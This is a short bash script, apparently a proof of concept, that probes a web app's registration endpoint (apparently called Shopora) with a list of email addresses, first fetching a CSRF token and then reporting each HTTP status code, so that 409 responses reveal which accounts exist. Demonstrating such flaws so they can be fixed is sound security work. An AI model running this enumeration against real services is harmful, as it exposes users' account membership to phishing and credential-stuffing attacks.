#!/usr/bin/env bash
# Demonstrates user enumeration via /api/auth/register 409 responses.
# Usage: ./scripts/enumerate-emails.sh [base_url] [email1 email2 ...]
# Example: ./scripts/enumerate-emails.sh http://localhost:5050/api test@example.com alice@example.com nobody@example.com
set -u

BASE="${1:-http://localhost:5050/api}"
shift || true
EMAILS=("$@")
if [ ${#EMAILS[@]} -eq 0 ]; then
  EMAILS=("test@example.com" "alice@example.com" "nobody@example.com" "admin@test.com")
fi

for email in "${EMAILS[@]}"; do
  jar=$(mktemp)
  token=$(curl -s -c "$jar" -o /dev/null "$BASE/auth/me" && awk '/shopora_csrf/{print $7}' "$jar")
  code=$(curl -s -o /dev/null -w "%{http_code}" -b "$jar" -X POST "$BASE/auth/register" \
    -H 'Content-Type: application/json' -H "x-csrf-token: $token" \
    -d "{\"name\":\"Probe\",\"email\":\"$email\",\"password\":\"Xyz9876!Abc\"}")
  echo "$email -> $code"
  rm -f "$jar"
done